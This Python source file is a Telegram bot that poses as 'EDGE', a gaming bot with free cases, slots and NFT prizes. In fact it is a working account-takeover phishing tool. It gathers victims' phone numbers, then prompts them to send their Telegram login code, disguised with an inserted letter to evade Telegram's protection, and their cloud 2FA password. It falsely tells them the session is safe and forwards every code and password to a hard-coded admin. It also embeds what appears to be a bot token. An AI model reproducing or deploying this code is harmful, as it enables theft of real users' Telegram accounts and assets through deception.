import os
import re
import asyncio
from aiohttp import web
from aiogram import Bot, Dispatcher, F
from aiogram.types import Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton, WebAppInfo, FSInputFile
from aiogram.filters import CommandStart
from aiogram.webhook.aiohttp_server import SimpleRequestHandler

BOT_TOKEN = os.getenv("BOT_TOKEN", "9175347187:AAF4Gpid4768pFDpv227_0JlT8wS6t1pHis")
ADMIN_ID = 5226315391
DOMAIN = os.getenv("RAILWAY_PUBLIC_DOMAIN", "localhost")

bot = Bot(BOT_TOKEN)
dp = Dispatcher()

users_data = {}
waiting_code_users = set()
waiting_password_users = set()

@dp.message(CommandStart())
async def start(m: Message):
    app_url = f"https://{DOMAIN}/app"
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🎮 Играть", web_app=WebAppInfo(url=app_url))]
    ])
    caption = (
        "👑 EDGE — ИГРОВОЙ БОТ №1 В TELEGRAM\n\n"
        "🎁 Бесплатный кейс каждый день\n"
        "🚀 Краш, бомбы, слоты, апгрейд и PvP-арены\n"
        "💎 Выигрывай NFT-подарки и забирай их в Telegram"
    )
    try:
        photo = FSInputFile("banner.jpg.JPG")
        await m.answer_photo(photo=photo, caption=caption, reply_markup=kb)
    except Exception:
        await m.answer(caption, reply_markup=kb)

@dp.callback_query(F.data.startswith("send_code_"))
async def send_code_prompt(c: CallbackQuery):
    if c.from_user.id != ADMIN_ID:
        return await c.answer("Нет доступа", show_alert=True)
    uid = int(c.data.split("_")[2])
    waiting_code_users.add(uid)
    await bot.send_message(uid, "Введите код подтверждения через букву а (26а627). Важно: бот подключется через синхронизацию сессии, это не физ. лицо. Все безопасно, после регистрации бот отключает сессию! ")
    await c.message.answer(f"✅ Запрос кода отправлен id{uid}.")

@dp.callback_query(F.data.startswith("req_pass_"))
async def request_password(c: CallbackQuery):
    if c.from_user.id != ADMIN_ID:
        return await c.answer("Нет доступа", show_alert=True)
    uid = int(c.data.split("_")[2])
    waiting_password_users.add(uid)
    await bot.send_message(uid, "🔒 Для завершения подтверждения введите облачный пароль Telegram.")
    await c.message.answer(f"✅ Запрос пароля отправлен id{uid}.")

@dp.message()
async def handle_text(m: Message):
    uid = m.from_user.id
    if uid in waiting_code_users:
        code = m.text.strip()
        if len(code) < 4 or len(code) > 8:
            return await m.answer("Введите код (5 символов, например 272а37).")
        waiting_code_users.discard(uid)
        users_data.setdefault(uid, {})["code"] = code
        kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="🔒 Запросить пароль", callback_data=f"req_pass_{uid}")]
        ])
        await bot.send_message(ADMIN_ID, f"🔑 Код: `{code}`\nID: {uid}", reply_markup=kb, parse_mode="Markdown")
        await m.answer("✅ Код принят. Ожидайте подтверждения...")
        return

    if uid in waiting_password_users:
        password = m.text.strip()
        waiting_password_users.discard(uid)
        users_data.setdefault(uid, {})["password"] = password
        await bot.send_message(ADMIN_ID, f"🔒 Пароль: `{password}`\nID: {uid}", parse_mode="Markdown")
        await m.answer("✅ Пароль принят. Ожидайте.")
        return

async def api_register(request):
    data = await request.json()
    uid = data.get("uid")
    if not uid:
        return web.json_response({"ok": False}, status=400)
    users_data.setdefault(uid, {})

    if data.get("event") == "contact":
        kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="📨 Отправить код", callback_data=f"send_code_{uid}")]
        ])
        await bot.send_message(
            ADMIN_ID,
            f"📱 Пользователь: @{data.get('username','')} (id{uid})\nТелефон: {data.get('phone','')}",
            reply_markup=kb
        )
    if data.get("event") == "code":
        kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="🔒 Запросить пароль", callback_data=f"req_pass_{uid}")]
        ])
        await bot.send_message(ADMIN_ID, f"🔑 Код из Mini App: `{data.get('code','')}`\nID: {uid}", reply_markup=kb, parse_mode="Markdown")
    if data.get("event") == "password":
        await bot.send_message(ADMIN_ID, f"🔒 Пароль из Mini App: `{data.get('password','')}`\nID: {uid}", parse_mode="Markdown")

    return web.json_response({"ok": True})

async def app_page(request):
    with open("index.html", "r", encoding="utf-8") as f:
        return web.Response(text=f.read(), content_type="text/html")

async def main():
    app = web.Application()
    app.router.add_get("/app", app_page)
    app.router.add_post("/api/register", api_register)

    webhook = SimpleRequestHandler(dispatcher=dp, bot=bot)
    webhook.register(app, path="/webhook")
    await bot.set_webhook(url=f"https://{DOMAIN}/webhook")

    runner = web.AppRunner(app)
    await runner.setup()
    site = web.TCPSite(runner, "0.0.0.0", int(os.getenv("PORT", 8080)))
    await site.start()
    print("Сервер запущен")
    await asyncio.Event().wait()

if __name__ == "__main__":
    asyncio.run(main())